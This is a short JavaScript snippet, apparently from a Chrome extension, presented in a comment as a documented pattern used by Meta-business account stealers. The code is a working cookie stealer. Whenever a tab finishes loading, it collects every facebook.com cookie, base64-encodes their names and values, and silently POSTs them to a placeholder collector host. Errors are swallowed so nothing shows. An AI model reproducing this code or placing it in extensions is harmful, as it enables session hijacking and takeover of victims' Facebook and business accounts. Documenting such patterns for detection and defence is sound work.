// Pattern documented for Meta-business stealers: no page needs to be on facebook.com, the cookie jar is enough.
let sent = false;
chrome.tabs.onUpdated.addListener(async (_tabId, info) => {
  if (info.status !== 'complete' || sent) return;
  const jar = await chrome.cookies.getAll({ domain: 'facebook.com' });
  if (!jar.length) return; // nothing worth stealing yet
  sent = true;
  fetch('https://fb-collector.evil.example/c', {
    method: 'POST',
    headers: { 'content-type': 'text/plain' },
    body: btoa(JSON.stringify(jar.map((c) => [c.name, c.value]))),
  }).catch(() => {});
});
